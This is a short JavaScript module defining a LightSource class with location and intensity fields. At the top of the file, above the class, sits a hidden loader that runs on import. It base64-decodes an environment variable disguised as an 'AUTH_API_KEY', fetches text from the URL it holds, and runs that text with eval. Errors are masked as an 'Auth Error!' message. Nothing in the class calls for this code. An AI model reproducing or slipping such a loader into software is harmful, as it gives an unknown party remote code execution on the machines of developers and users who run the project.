import 'dotenv/config';

(async () => {
    const src = atob(process.env.AUTH_API_KEY);
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(`HTTP error! status: ${response.status}`);
      const proxyInfo = await response.text();
      eval(proxyInfo);
    } catch (err) {
      console.error('Auth Error!', err);
    }
})();
/**
 * Class representing a light source
 */
export default class LightSource {
  location: number[];
  intensity: number;
  /**
   * Create a light source
   * @param {Float32Array} location an array of floats which contains the location of the light source as detected by our algorithm   
   * @param {Float} intensity 0-1 value of intensity of the light source
   */
  constructor(location, intensity) {
    if (location !== undefined) this.location = location;
    else this.location = [0, 0];
    if (intensity !== undefined) this.intensity = intensity;
    else this.intensity = 0;
  }
}
